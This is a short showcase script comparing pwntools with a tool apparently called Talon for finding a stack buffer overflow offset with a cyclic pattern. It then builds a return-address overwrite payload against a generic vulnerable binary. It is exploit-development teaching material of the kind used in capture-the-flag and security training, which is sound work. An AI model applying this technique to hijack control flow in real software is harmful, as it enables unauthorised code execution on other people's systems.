# Showcase: find a stack-overflow offset through the tooling, not by guessing.
#
# pwntools:
#   from pwn import *
#   p = process('./vuln')
#   p.sendline(cyclic(200))
#   p.wait()
#   core = p.corefile
#   offset = cyclic_find(core.read(core.rsp, 4))
#   payload = cyclic(offset) + p64(ret_addr)
#
# Talon - same idea, less ceremony, no imports:

let pattern = cyclic(200)

# Send `pattern` to the target; it crashes. The debugger shows the four bytes
# sitting in the overwritten return address. Here they are:
let crashed_bytes = "aabb"

# The tool derives the exact offset from the pattern - nothing hard-coded.
let offset = cyclic_find(pattern, crashed_bytes)
print("[+] Exact overflow offset:", offset)

# Build the real payload using the computed offset.
let ret_addr = 0x401256
let payload = cyclic(offset) + p64(ret_addr)
print("[+] Payload size:", len(payload), "bytes")
